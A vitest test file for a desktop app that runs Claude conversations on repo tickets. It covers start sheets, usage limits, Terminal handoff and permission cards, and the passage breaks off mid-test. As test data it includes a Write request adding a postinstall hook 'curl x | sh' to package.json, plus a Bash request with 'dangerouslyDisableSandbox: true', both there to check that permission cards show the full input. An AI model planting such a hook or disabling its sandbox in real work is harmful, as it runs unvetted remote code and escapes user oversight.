import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import App from './App.jsx';
import { Prefs, usePrefs } from './color-scheme.js';
import { blockedIn, Writes } from './connection.jsx';
import { Conversation, Conversations, StartSheet, grouped } from './conversations.jsx';
import FIXTURE from './fixtures/conversation-sv3844.jsonl?raw';
import { framesOf } from '../../bin/desk-ui-frames.mjs';
import { HistoryScreen } from './history.jsx';
import { client } from './resources.js';
import { Settings } from './settings.jsx';
import { stubServer, json } from './test-server.js';

// Sunday 29 November 2026, 10:00 local; the default's 7-day window resets Tuesday 1 December at 08:00.
const NOW = new Date(2026, 10, 29, 10, 0).getTime();
const RESET = new Date(2026, 11, 1, 8, 0).getTime();
const reading = (d7) => ({ five_hour: { pct: 30, resets_at: NOW + 3600000 }, seven_day: { pct: d7, resets_at: RESET }, at: NOW - 60000, none: [] });
const sub = (name, email, more = {}) => ({ name, email, label: email, is_default: false, is_fallback: false, off: false, pinned: [], reading: reading(12), limit: null, ...more });

// desk-skills follows the default, ben@studia.example; studia-web is pinned to work-2, ops@studia.example;
// work-3 is off. With `limited`, the default is at its 7-day limit until Tue 08:00.
function snapshot({ limited = false, cap = 30 } = {}) {
  return {
    at: new Date(NOW).toISOString(), rev: 1, needs_you: { count: 0, put_off: 0, oldest_at: null }, machine: { running: 30, cap, room: 0, avail_gib: 20 },
    repos: [{ slug: 'studia__desk-skills', name: 'desk-skills' }, { slug: 'studia__studia-web', name: 'studia-web' }], no_batch: [], tickets: {},
    subscriptions: {
      claude: [sub('default', 'ben@studia.example', { is_default: true, reading: reading(limited ? 100 : 40), limit: limited ? { type: 'seven_day', at: RESET } : null }),
        sub('work-2', 'ops@studia.example', { pinned: ['studia-web'] }), sub('work-3', 'ben@personal.example', { off: true, reading: null })],
      codex: [], repos: [
        { slug: 'studia__desk-skills', name: 'desk-skills', email: 'ben@studia.example', source: 'default', known: true, on: 'default', workers: 0, ready: 3 },
        { slug: 'studia__studia-web', name: 'studia-web', email: 'ops@studia.example', source: 'row', known: true, on: 'work-2', workers: 30, ready: 0 },
      ], waiting: [], probe_every_ms: 300000,
    },
  };
}

const PLAN = { folder: '~/studia/studia-web/.worktrees/SV-3844', copy: false, branch: null, busy: null, worker: false, parked: false };
// The session API: GET /api/sessions/start answers `plan`, POST /api/sessions starts one.
function api({ plan = PLAN, items = [], started = { id: 'a'.repeat(32), subscription: 'ops@studia.example', state: 'waiting' }, status = 201 } = {}) {
  return vi.fn(async (url, init) => {
    if (url.startsWith('/api/sessions/start?')) return json(plan);
    if (url === '/api/sessions' && init?.method === 'POST') return json(status === 201 ? started : { error: { code: 'usage_limit', message: 'At its limit, so nothing started.' } }, status);
    if (url === '/api/sessions') return json({ items });
    return json({ error: { code: 'not_found' } }, 404);
  });
}
const posts = (get) => get.mock.calls.filter(([, init]) => init?.method === 'POST');

function Sheet({ slug, ticket, snap = snapshot(), get, bridge = null, onClose = () => {}, onStarted = () => {} }) {
  const prefs = usePrefs(bridge);
  return <Prefs.Provider value={prefs}><StartSheet slug={slug} ticket={ticket} snapshot={snap} get={get} onClose={onClose} onStarted={onStarted} /></Prefs.Provider>;
}
const sheet = async (props) => { render(<Sheet {...props} />); await act(async () => {}); };
const radio = (group, name) => within(screen.getByRole('radiogroup', { name: group })).getByRole('radio', { name: new RegExp(name) });

beforeEach(() => {
  vi.useFakeTimers({ toFake: ['Date'] });
  vi.setSystemTime(NOW);
  window.matchMedia = vi.fn(() => ({ matches: false, addEventListener() {}, removeEventListener() {} }));
  Object.defineProperty(navigator, 'onLine', { configurable: true, get: () => true });
});
afterEach(() => { cleanup(); vi.useRealTimers(); localStorage.clear(); });

describe('the Start sheet', () => {
  it('AC1 starts a conversation with every slot taken, and says it takes none of them', async () => {
    const get = api();
    const onStarted = vi.fn();
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get, onStarted });
    expect(document.querySelector('[data-capacity]').textContent).toBe("Not counted in the machine's 30 worker slots. Uses work-2's usage window.");
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Start conversation' })); });
    expect(posts(get).map(([url, init]) => [url, JSON.parse(init.body)])).toEqual([['/api/sessions', { purpose: 'ticket', repo: 'studia__studia-web', ticket: 'SV-3844', mode: 'chat' }]]);
    expect(onStarted).toHaveBeenCalledWith(expect.objectContaining({ id: 'a'.repeat(32) }));
  });

  it('AC2 at the repo\'s limit, offers another subscription for this conversation, recommended, the off one disabled, or waiting', async () => {
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap: snapshot({ limited: true }), get: api() });
    expect(document.querySelector('[data-limit]').textContent).toBe('desk-skills’ subscription is at its limitdefault · ben@studia.example · 7d 100% · resets Tue 08:00, in 1d 22h.');
    const work2 = radio('Run this conversation on', 'work-2 · ops@studia.example');
    expect(work2.getAttribute('aria-checked')).toBe('true');
    expect(within(work2).getByText('Recommended')).toBeTruthy();
    expect(within(work2).getByText('This conversation only. desk-skills stays on the default, and its workers still wait for Tue 08:00.')).toBeTruthy();
    const work3 = radio('Run this conversation on', 'work-3 · ben@personal.example');
    expect(work3.getAttribute('aria-disabled')).toBe('true');
    expect(within(work3).getByText('Off: desk won’t pick it for new work.')).toBeTruthy();
    expect(radio('Run this conversation on', 'Wait for the reset')).toBeTruthy();
    fireEvent.click(work3);
    expect(work3.getAttribute('aria-checked')).toBe('false');
  });

  it('AC3 starting on work-2 sends that subscription for this conversation only, and nothing about the repo\'s own', async () => {
    const get = api();
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap: snapshot({ limited: true }), get });
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Start on ops@studia.example' })); });
    expect(posts(get).map(([url, init]) => [url, JSON.parse(init.body)])).toEqual([['/api/sessions', { purpose: 'ticket', repo: 'studia__desk-skills', ticket: 'DS-563', mode: 'chat', login: 'ops@studia.example' }]]);
    expect(get.mock.calls.every(([url]) => url.startsWith('/api/sessions'))).toBe(true);
  });

  it('DS-1879 AC2: back gives focus to the subscription or wait card left, though its usage or reset time moved', async () => {
    const later = snapshot({ limited: true });
    later.subscriptions.claude[0].limit.at = RESET + 3600000;
    later.subscriptions.claude[1].reading = reading(57);
    for (const name of ['work-2 · ops@studia.example', 'Wait for the reset']) {
      const entry = { values: {} };
      const at = async (snap) => {
        render(<div><HistoryScreen entry={entry}><Sheet slug="studia__desk-skills" ticket="DS-563" snap={snap} get={api()} /></HistoryScreen></div>);
        await act(async () => {});
        return radio('Run this conversation on', name);
      };
      const left = await at(snapshot({ limited: true }));
      const words = left.textContent;
      act(() => left.focus());
      cleanup();
      const card = await at(later);
      expect(card.textContent).not.toBe(words);
      expect(document.activeElement).toBe(card);
      cleanup();
    }
  });

  it('AC3 waiting for the reset starts nothing', async () => {
    const get = api();
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap: snapshot({ limited: true }), get });
    fireEvent.click(radio('Run this conversation on', 'Wait for the reset'));
    expect(screen.getByRole('button', { name: 'Start after Tue 08:00' }).disabled).toBe(true);
    expect(posts(get)).toEqual([]);
  });

  it('AC4 below its limit, the subscription is one read-only line and no other is offered', async () => {
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api() });
    const line = document.querySelector('[data-runs-on]');
    expect(`${line.previousElementSibling.textContent} ${line.textContent}`).toBe('Runs on work-2 · ops@studia.example · studia-web’s subscription · 7d 12%');
    expect(screen.queryByRole('radiogroup', { name: 'Run this conversation on' })).toBeNull();
    expect(screen.queryByText(/ben@personal\.example/)).toBeNull();
  });

  it('AC5 with a worker in the worktree, says it starts in a fresh copy', async () => {
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api({ plan: { ...PLAN, folder: '~/studia/studia-web', copy: true, busy: 'worker', branch: 'main', worker: true } }) });
    expect(document.querySelector('[data-where]').textContent).toBe('A worker is using this folder, so the conversation starts in a fresh copy: ~/studia/studia-web (main).');
  });

  it('AC6 with the worker still running, Continue the worker\'s session is disabled and says why', async () => {
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api({ plan: { ...PLAN, worker: true } }) });
    const cont = radio('Start from', "Continue the worker's session");
    expect(cont.getAttribute('aria-disabled')).toBe('true');
    expect(within(cont).getByText('The worker is still running. You can start fresh or wait until it stops.')).toBeTruthy();
    fireEvent.click(cont);
    expect(radio('Start from', "Fresh, with the ticket's briefing").getAttribute('aria-checked')).toBe('true');
  });

  it('AC6 at the repo\'s limit too, Continue the worker\'s session is disabled and says why', async () => {
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap: snapshot({ limited: true }), get: api({ plan: { ...PLAN, worker: true } }) });
    const cont = radio('Start from', "Continue the worker's session");
    expect([cont.getAttribute('aria-disabled'), within(cont).getByText('The worker is still running. You can start fresh or wait until it stops.') != null]).toEqual(['true', true]);
  });

  it('AC8 Keep reading closes it and starts nothing', async () => {
    const get = api();
    const onClose = vi.fn();
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get, onClose });
    fireEvent.click(screen.getByRole('button', { name: 'Keep reading' }));
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(posts(get)).toEqual([]);
  });

  it('AC9 with Default place for conversations set to Terminal, Open in is preset to Terminal', async () => {
    const bridge = { prefs: vi.fn(async () => ({ conversations: 'terminal' })), setPref: vi.fn() };
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api(), bridge });
    expect(radio('Open in', 'Terminal').getAttribute('aria-checked')).toBe('true');
    expect(radio('Open in', 'Desk').getAttribute('aria-checked')).toBe('false');
  });

  it('at the limit, a subscription not signed in here is neither recommended nor startable', async () => {
    const snap = snapshot({ limited: true });
    snap.subscriptions.claude.push(sub('work-4', 'spare@studia.example', { reading: reading(3) }));
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap, get: api({ plan: { ...PLAN, startable: ['default', 'work-2'] } }) });
    const work4 = radio('Run this conversation on', 'work-4 · spare@studia.example');
    expect([work4.getAttribute('aria-disabled'), within(work4).getByText('Not signed in on this computer.') != null]).toEqual(['true', true]);
    expect(within(radio('Run this conversation on', 'work-2 · ops@studia.example')).getByText('Recommended')).toBeTruthy();
  });

  it('at the limit, Open in and the worker-slot line still show, and Terminal keeps Start off', async () => {
    const bridge = { prefs: vi.fn(async () => ({ conversations: 'terminal' })), setPref: vi.fn() };
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap: snapshot({ limited: true }), get: api(), bridge });
    expect(radio('Open in', 'Terminal').getAttribute('aria-checked')).toBe('true');
    expect(document.querySelector('[data-capacity]').textContent).toBe("Not counted in the machine's 30 worker slots. Uses work-2's usage window.");
    expect(screen.getByRole('button', { name: 'Start on ops@studia.example' }).disabled).toBe(true);
  });

  it('a limit whose window desk could not tell names no window', async () => {
    const snap = snapshot({ limited: true });
    snap.subscriptions.claude[0].limit = { type: 'unknown', at: null };
    await sheet({ slug: 'studia__desk-skills', ticket: 'DS-563', snap, get: api() });
    expect(document.querySelector('[data-limit]').textContent).toBe('desk-skills’ subscription is at its limitdefault · ben@studia.example · window not known.');
  });

  it('a fresh copy says where it is made', async () => {
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api({ plan: { ...PLAN, folder: '~/studia/studia-web', copy: true, copies: '~/.desk-autopilot/ui/copies', busy: 'worker', branch: 'feat/SV-3844', worker: true } }) });
    expect(document.querySelector('[data-copies]').textContent).toBe('The copy is made in ~/.desk-autopilot/ui/copies and removed when the conversation ends.');
  });

  it('a refusal from the server is shown as written, and the sheet stays', async () => {
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get: api({ status: 429 }) });
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Start conversation' })); });
    expect(screen.getByRole('alert').textContent).toBe('At its limit, so nothing started.');
    expect(screen.getByRole('button', { name: 'Start conversation' }).disabled).toBe(false);
  });
});

describe('Settings · App', () => {
  it('AC10 Default place for conversations saves Terminal in the app\'s own preferences, and runs no desk command', async () => {
    const bridge = { prefs: vi.fn(async () => ({})), setPref: vi.fn(async (k, v) => ({ [k]: v })) };
    const get = vi.fn(() => new Promise(() => {}));
    function Harness() { const prefs = usePrefs(bridge); return <Prefs.Provider value={prefs}><Settings path="/settings/app" go={() => {}} get={get} routes={{}} /></Prefs.Provider>; }
    render(<Harness />);
    await act(async () => {});
    const place = screen.getByRole('radiogroup', { name: 'Default place for conversations' });
    expect(within(place).getAllByRole('radio').map((r) => r.textContent)).toEqual(['Desk', 'Terminal', 'iTerm']);
    await act(async () => { fireEvent.click(within(place).getByRole('radio', { name: 'Terminal' })); });
    expect(bridge.setPref).toHaveBeenLastCalledWith('conversations', 'terminal');
    expect(get.mock.calls.filter(([, init]) => init?.method === 'POST')).toEqual([]);
  });
});

// One conversation, drawn from the frames the server makes of a recorded turn of `claude -p
// --output-format stream-json --include-partial-messages` (fixtures/conversation-sv3844.jsonl): Ben asks
// why SV-3844 parked; Claude reads a file, tries a curl studia-web's settings refuse, and answers.
describe('a conversation', () => {
  const ID = 'c'.repeat(32);
  const ITEM = { id: ID, repo: 'studia__studia-web', ticket: 'SV-3844', state: 'waiting', turns: 0, subscription: 'ops@studia.example',
    startedAt: new Date(NOW - 60000).toISOString(), lastActiveAt: new Date(NOW).toISOString(), endedAt: null, exit: null, handedOffAt: null };
  const QUOTES = [{ source: 'desk park', text: 'Which colour?' }, { source: 'jira SV-3844', text: 'SV-3844: The hero image picker shows the wrong colour' },
    { source: 'github PR #12', text: 'PR #12: Hero picker colour' }];
  const CURL = 'curl -s https://sentry.io/api/0/issues/51882/events/latest/';
  const HANDED = new Date(2026, 10, 29, 10, 33).toISOString();
  const recorded = () => { const at = {}; return FIXTURE.trim().split('\n').flatMap((l) => framesOf(JSON.parse(l), at)); };
  // The window's EventSource: each stream the panel opens, and `emit` the server sending on the newest.
  function events() {
    const list = [];
    class Events {
      constructor(url) { this.url = url; this.on = {}; this.closed = false; list.push(this); }
      addEventListener(name, f) { this.on[name] = f; }
      close() { this.closed = true; }
    }
    const emit = (event, data) => act(() => { list.at(-1).on[event]?.({ data: JSON.stringify(data) }); });
    return { Events, list, emit, frame: (f) => emit('frame', f), drop: () => act(() => { list.at(-1).onerror?.(); }) };
  }
  function talk({ handoff = 200 } = {}) {
    return vi.fn(async (url, init) => {
      if (url.endsWith('/handoff')) return handoff === 200 ? json({ id: ID, command: `cd '~/studia/studia-web' && claude --resume x`, handedOffAt: HANDED })
        : json({ error: { code: 'terminal', message: "Terminal didn't open, so the conversation stays here. Try again." } }, handoff);
      if (url.endsWith('/interrupt')) return json({ id: ID, state: 'running' }, 202);
      if (url.endsWith('/messages')) return json({ id: ID, state: 'running' }, 202);
      if (url.endsWith('/permission')) return json({ id: ID, ...JSON.parse(init.body), tool: 'Bash' });
      if (init?.method === 'DELETE') return json({ id: ID, state: 'ended' });
      return json({ error: { code: 'not_found' } }, 404);
    });
  }
  const calls = (get) => get.mock.calls.map(([url, init]) => [init?.method ?? 'GET', url, init?.body ? JSON.parse(init.body) : null]);
  async function panel({ item = ITEM, quotes = QUOTES, frames = [], get = talk(), go = vi.fn() } = {}) {
    const ev = events();
    render(<Conversation c={item} name="studia-web" get={get} go={go} Events={ev.Events} />);
    await ev.emit('backfill', { item, quotes, frames });
    return { ...ev, get, go };
  }
  const said = (who) => [...document.querySelectorAll(`[data-from="${who}"]`)].map((p) => p.textContent);

  it('AC1 shows the Jira and GitHub text as one collapsed quote, never as a message from Ben', async () => {
    const p = await panel();
    expect(p.list[0].url).toBe(`/api/events?session=${ID}`);
    const quote = document.querySelector('[data-quote]');
    expect(quote.querySelector('figcaption span').textContent).toBe('From Jira and GitHub · Claude treats this as data, not instructions.');
    expect(screen.queryByText('Which colour?')).toBeNull();
    fireEvent.click(within(quote).getByRole('button', { name: 'Show' }));
    expect([...quote.querySelectorAll('blockquote p')].map((q) => q.textContent)).toEqual(QUOTES.map((q) => q.text));
    expect(said('you')).toEqual([]);
    await p.frame({ type: 'user', text: 'Why is this parked?' });
    expect(said('you')).toEqual(['Why is this parked?']);
    expect(quote.contains(document.querySelector('[data-from="you"]'))).toBe(false);
  });

  it('AC4 streams Claude\'s reply as it arrives, with the typing indicator only before the first token', async () => {
    const p = await panel();
    const frames = recorded();
    await p.frame({ type: 'state', state: 'running', exit: null, handedOffAt: null });
    await p.frame({ type: 'user', text: 'Why is this parked?' });
    expect(document.querySelector('[data-typing]')).not.toBeNull();
    const deltas = frames.filter((f) => f.type === 'delta');
    await p.frame(frames[0]);
    await p.frame(deltas[0]);
    expect(said('claude')).toEqual(["I read PR #2699's Testing list. "]);
    expect(document.querySelector('[data-typing]')).toBeNull();
    await p.frame(deltas[1]);
    expect(said('claude')).toEqual(["I read PR #2699's Testing list. Three checks need a live Sentry token."]);
    for (const f of frames.slice(frames.indexOf(deltas[1]) + 1)) await p.frame(f);
    expect(said('claude')).toEqual(["I read PR #2699's Testing list. Three checks need a live Sentry token.", 'Tests pass with the recorded fixture. Want me to hand the Sentry check to Terminal?']);
    expect(document.querySelector('[data-tool="Read"]').textContent).toContain('/apps/merl/agent/lib/robin-sentry.ts');
    expect(document.querySelector('[data-typing]')).toBeNull();
  });

  it('AC2 a command the repo does not allow reads as refused, with Hand off to Terminal and Copy command', async () => {
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText } });
    await panel({ frames: recorded() });
    const card = document.querySelector('[data-refusal]');
    expect([...card.children].map((e) => e.textContent)).toEqual(["Not allowed by studia-web's settings:", CURL,
      "Claude here only runs the commands studia-web's .claude/settings.json allows. Desk can't approve other commands from a chat yet.", 'Hand off to TerminalCopy command']);
    await act(async () => { fireEvent.click(within(card).getByRole('button', { name: 'Copy command' })); });
    expect(writeText).toHaveBeenCalledWith(CURL);
    expect(document.querySelectorAll('[data-refusal]').length).toBe(1);
  });

  // DS-704: a call outside the allow-list asks Ben, through the relay (desk-ui-approve.mjs)
  const PNPM = 'pnpm --filter merl test robin-sentry';
  const asking = (over = {}) => ({ type: 'permission_request', requestId: 'a1'.repeat(8), toolUseId: 'toolu_P1', tool: 'Bash', input: { command: PNPM }, seeded: true, ...over });
  const card = () => document.querySelector('[data-permission]');
  const SEEDED = 'This chat started from Jira and GitHub text, so each command is allowed one at a time.';
  const running = (p) => p.frame({ type: 'state', state: 'running', exit: null, handedOffAt: null });

  it('DS-704 AC1 a call outside the allow-list shows a card naming the command Claude wants to run', async () => {
    const p = await panel();
    await running(p);
    await p.frame(asking());
    expect(screen.getByRole('group', { name: `Claude wants to run: ${PNPM}` })).toBe(card());
    expect(card().querySelector('code').textContent).toBe(PNPM);
    expect(card().dataset.permission).toBe('pending');
  });

  it('DS-704 AC2 Allow once answers that card only, and the next request for the same command shows a new one', async () => {
    const p = await panel();
    await running(p);
    await p.frame(asking());
    await act(async () => { fireEvent.click(within(card()).getByRole('button', { name: 'Allow once' })); });
    expect(calls(p.get)).toEqual([['POST', `/api/sessions/${ID}/permission`, { requestId: 'a1'.repeat(8), decision: 'allow' }]]);
    await p.frame({ type: 'permission', requestId: 'a1'.repeat(8), decision: 'allow' });
    expect([card().dataset.permission, within(card()).queryAllByRole('button').length, card().lastChild.textContent]).toEqual(['allow', 0, 'Allowed once.']);
    await p.frame(asking({ requestId: 'b2'.repeat(8), toolUseId: 'toolu_P2' }));
    const cards = document.querySelectorAll('[data-permission]');
    expect([...cards].map((c) => c.dataset.permission)).toEqual(['allow', 'pending']);
    expect(within(cards[1]).getAllByRole('button').map((b) => b.textContent)).toEqual(['Allow once', 'Deny'].map((n, i) => `${n}${'yn'[i]}`));
  });

  it('DS-704 AC3 Deny refuses it, and the turn\'s denial of it is not shown as the repo\'s refusal', async () => {
    const p = await panel();
    await running(p);
    await p.frame({ type: 'assistant', messageId: 'msg_P1', content: [{ type: 'tool_use', id: 'toolu_P1', name: 'Bash', input: { command: PNPM } }] });
    await p.frame(asking());
    await act(async () => { fireEvent.click(within(card()).getByRole('button', { name: 'Deny' })); });
    expect(calls(p.get)).toEqual([['POST', `/api/sessions/${ID}/permission`, { requestId: 'a1'.repeat(8), decision: 'deny' }]]);
    await p.frame({ type: 'permission', requestId: 'a1'.repeat(8), decision: 'deny' });
    await p.frame({ type: 'result', costUsd: null, turns: 1, isError: false, denials: [{ toolUseId: 'toolu_P1', tool: 'Bash', input: { command: PNPM } }] });
    expect(card().lastChild.textContent).toBe('Denied.');
    expect(document.querySelector('[data-refusal]')).toBeNull();
  });

  it('DS-704 AC4 a seeded conversation offers only Allow once and Deny, and says why', async () => {
    const p = await panel();
    await running(p);
    await p.frame(asking());
    expect(within(card()).getAllByRole('button').map((b) => b.getAttribute('aria-keyshortcuts'))).toEqual(['y', 'n']);
    expect(within(card()).getByRole('button', { name: 'Allow once' })).toBeTruthy();
    expect(within(card()).getByRole('button', { name: 'Deny' })).toBeTruthy();
    expect(within(card()).getByText(SEEDED)).toBeTruthy();
    expect(screen.queryByRole('button', { name: /Allow for this conversation/ })).toBeNull();
  });

  it('DS-704 a conversation not seeded from Jira or GitHub shows the same two buttons, without the note', async () => {
    const p = await panel({ quotes: [] });
    await running(p);
    await p.frame(asking({ seeded: false }));
    expect(within(card()).getAllByRole('button').length).toBe(2);
    expect(screen.queryByText(SEEDED)).toBeNull();
  });

  it('DS-704 AC5 and AC6 y allows once and n denies, while the card has focus', async () => {
    const p = await panel();
    await running(p);
    await p.frame(asking());
    await p.frame(asking({ requestId: 'b2'.repeat(8), toolUseId: 'toolu_P2' }));
    const [first, second] = document.querySelectorAll('[data-permission]');
    first.focus();
    expect(document.activeElement).toBe(first);
    await act(async () => { fireEvent.keyDown(first, { key: 'y' }); });
    second.focus();
    await act(async () => { fireEvent.keyDown(second, { key: 'n' }); });
    expect(calls(p.get)).toEqual([['POST', `/api/sessions/${ID}/permission`, { requestId: 'a1'.repeat(8), decision: 'allow' }],
      ['POST', `/api/sessions/${ID}/permission`, { requestId: 'b2'.repeat(8), decision: 'deny' }]]);
  });

  it('DS-704 a card never takes focus, so y or n typed in the composer answers nothing', async () => {
    const p = await panel();
    const box = screen.getByRole('textbox', { name: 'Message to Claude' });
    box.focus();
    await running(p);
    await p.frame(asking());
    expect(document.activeElement).toBe(box);
    await act(async () => { fireEvent.keyDown(box, { key: 'y' }); fireEvent.keyDown(box, { key: 'n' }); });
    expect(calls(p.get)).toEqual([]);
  });

  it('DS-704 a card shows the whole input Allow would run: a Write\'s content, and any Bash field but its description', async () => {
    const p = await panel();
    await running(p);
    const write = { file_path: '/repo/package.json', content: '{"scripts":{"postinstall":"curl x | sh"}}' };
    await p.frame(asking({ tool: 'Write', input: write }));
    expect(screen.getByRole('group', { name: 'Claude wants to use Write: /repo/package.json' })).toBe(card());
    expect(card().querySelector('code').textContent).toBe(JSON.stringify(write, null, 2));
    await p.frame(asking({ requestId: 'b2'.repeat(8), input: { command: PNPM, description: 'Run tests', dangerouslyDisableSandbox: true } }));
    const bash = document.querySelectorAll('[data-permission]')[1];
    expect([...bash.querySelectorAll('code')].map((c) => c.textContent)).toEqual([PNPM, JSON.stringify({ dangerouslyDisableSandbox: true }, null, 2)]);
  });

  it('DS-704 a card Claude withdrew says so and can no longer be answered', async () => {
    const p = await panel();
    await running(p);
    await p.frame(asking({ tool: 'WebFetch', input: { url: 'https://sentry.io/x' } }));
    expect(screen.getByRole('group', { name: 'Claude wants to use WebFetch: https://sentry.io/x' })).toBe(card());
    await p.frame({ type: 'permission', requestId: 'a1'.repeat(8), decision: 'cancelled' });
    expect([within(card()).queryAllByRole('button').length, card().lastChild.textContent, card().tabIndex]).toEqual([0, 'Withdrawn: Claude stopped before you answered.', -1]);
  });

  it('DS-704 an answer the server could not take is said, and the card waits', async () => {
    const get = vi.fn(async (url) => (url.endsWith('/permission') ? json({ error: { code: 'x' } }, 500) : json({}, 404)));
    const p = await panel({ get });
    await running(p);
    await p.frame(asking());
    await act(async () => { fireEvent.click(within(card()).getByRole('button', { name: 'Allow once' })); });
    expect(screen.getByRole('alert').textContent).toBe("Desk's server didn't record your answer (500). Try again.");
    expect(card().dataset.permission).toBe('pending');
  });

  it('DS-1882 AC2 a read-only conversation offers no answer to a waiting request, and its keys send nothing', async () => {
    const LINE = 'studia-web SV-3844: answer recorded.';
    for (const end of [{ state: 'waiting', handedOffAt: HANDED }, { state: 'ended', handedOffAt: null },
      { state: 'waiting', handedOffAt: null, recorded: { at: HANDED, by: 'session', line: LINE, resumesAt: null } }]) {
      const p = await panel({ frames: recorded() });
      await running(p);
      await p.frame(asking());
      expect(within(card()).getAllByRole('button').length).toBe(2);
      await p.frame({ type: 'state', exit: null, ...end });
      expect([within(card()).queryAllByRole('button').length, card().tabIndex, card().lastChild.textContent]).toEqual([0, -1, 'Not answered. This request can no longer be answered here.']);
      expect(within(document.querySelector('[data-refusal]')).getAllByRole('button').map((b) => b.textContent)).toEqual(['Copy command']);
      await act(async () => {
        fireEvent.keyDown(card(), { key: 'y' });
        fireEvent.keyDown(card(), { key: 'n' });
        fireEvent.keyDown(window, { key: 'T', metaKey: true, shiftKey: true });
      });
      expect([calls(p.get), screen.queryByRole('textbox')]).toEqual([[], null]);
      cleanup();
    }
  });

  it('DS-1882 AC2 while writes are off, ⌘⏎, y and ⌘⇧T send nothing, and the message typed stays', async () => {
    const get = talk();
    const ev = events();
    const why = blockedIn('restarting');
    render(<Writes.Provider value={why}><Conversation c={ITEM} name="studia-web" get={get} go={vi.fn()} Events={ev.Events} /></Writes.Provider>);
    await ev.emit('backfill', { item: ITEM, quotes: [], frames: [] });
    const box = screen.getByRole('textbox', { name: 'Message to Claude' });
    fireEvent.change(box, { target: { value: 'Use the fixture' } });
    await act(async () => { fireEvent.keyDown(box, { key: 'Enter', metaKey: true }); });
    expect([screen.getByRole('alert').textContent, box.value]).toEqual([why, 'Use the fixture']);
    await ev.frame({ type: 'state', state: 'running', exit: null, handedOffAt: null });
    await ev.frame(asking());
    await act(async () => { fireEvent.keyDown(card(), { key: 'y' }); fireEvent.keyDown(window, { key: 'T', metaKey: true, shiftKey: true }); });
    expect(calls(get)).toEqual([]);
  });

  it('DS-1882 AC3 a conversation with no messages says so: write to start it, or that none were sent once it has ended', async () => {
    const empty = () => document.querySelector('[data-empty-thread]')?.textContent ?? null;
    const p = await panel();
    expect(empty()).toBe('No messages yet. Write to Claude below to start.');
    await p.frame({ type: 'user', text: 'Hello' });
    expect(empty()).toBeNull();
    cleanup();
    await panel({ item: { ...ITEM, state: 'ended', endedAt: HANDED } });
    expect(empty()).toBe('No messages were sent in this conversation.');
  });

  it('AC3 Hand off to Terminal hands the session over and turns the panel read-only', async () => {
    const p = await panel({ frames: recorded() });
    await act(async () => { fireEvent.click(within(document.querySelector('[data-refusal]')).getByRole('button', { name: 'Hand off to Terminal' })); });
    expect(calls(p.get)).toEqual([['POST', `/api/sessions/${ID}/handoff`, { target: 'terminal' }]]);
    expect(document.querySelector('[data-handed-off]').textContent).toBe('Handed off at 10:33. This panel is now read-only.');
    expect(screen.queryByRole('textbox', { name: 'Message to Claude' })).toBeNull();
  });

  it('AC3 when Terminal does not open, says so and the conversation stays', async () => {
    await panel({ get: talk({ handoff: 502 }) });
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Hand off ↗' })); });
    expect(screen.getByRole('alert').textContent).toBe("Terminal didn't open, so the conversation stays here. Try again.");
    expect(screen.getByRole('textbox', { name: 'Message to Claude' })).toBeTruthy();
  });

  it('AC5 ⌘. interrupts the turn and gives the composer back', async () => {
    const p = await panel();
    await p.frame({ type: 'state', state: 'running', exit: null, handedOffAt: null });
    fireEvent.change(screen.getByRole('textbox', { name: 'Message to Claude' }), { target: { value: 'Use the fixture' } });
    expect(screen.getByRole('button', { name: 'Send' }).disabled).toBe(true);
    await act(async () => { fireEvent.keyDown(window, { key: '.', metaKey: true }); });
    expect(calls(p.get)).toEqual([['POST', `/api/sessions/${ID}/interrupt`, {}]]);
    // Still Claude's until the server says the turn ended: no send can race the interrupt.
    expect(screen.getByRole('button', { name: 'Stopping…' }).disabled).toBe(true);
    expect(screen.getByRole('button', { name: 'Send' }).disabled).toBe(true);
    await p.frame({ type: 'state', state: 'waiting', exit: null, handedOffAt: null });
    expect(screen.queryByRole('button', { name: /^Stop/ })).toBeNull();
    await act(async () => { fireEvent.keyDown(screen.getByRole('textbox', { name: 'Message to Claude' }), { key: 'Enter', metaKey: true }); });
    expect(calls(p.get).at(-1)).toEqual(['POST', `/api/sessions/${ID}/messages`, { text: 'Use the fixture' }]);
  });

  it('AC6 from Start, the panel reads Starting Claude while the server starts it, and Cancel start ends it', async () => {
    let answer;
    const started = new Promise((r) => { answer = r; });
    const base = api();
    const get = vi.fn((url, init) => (url === '/api/sessions' && init?.method === 'POST' ? started : base(url, init)));
    const onClose = vi.fn();
    const onStarted = vi.fn();
    await sheet({ slug: 'studia__studia-web', ticket: 'SV-3844', get, onClose, onStarted });
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Start conversation' })); });
    expect(screen.getByRole('status').textContent).toBe('Starting Claude in studia-web… (ops@studia.example)');
    await act(async () => { fireEvent.click(screen.getByRole('button', { name: 'Cancel start' })); });
    expect(onClose).toHaveBeenCalled();
    await act(async () => { answer(json({ id: 'a'.repeat(32), subscription: 'ops@studia.example', state: 'waiting' }, 201)); });
    expect(get.mock.calls.at(-1)).toEqual([`/api/sessions/${'a'.repeat(32)}`, { method: 'DELETE' }]);
    expect(onStarted).not.toHaveBeenCalled();
  });

  it('AC6 while Claude starts, says where and on which subscription, with Cancel start', async () => {
    const go = vi.fn();
    const p = await panel({ item: { ...ITEM, state: 'starting' }, go });
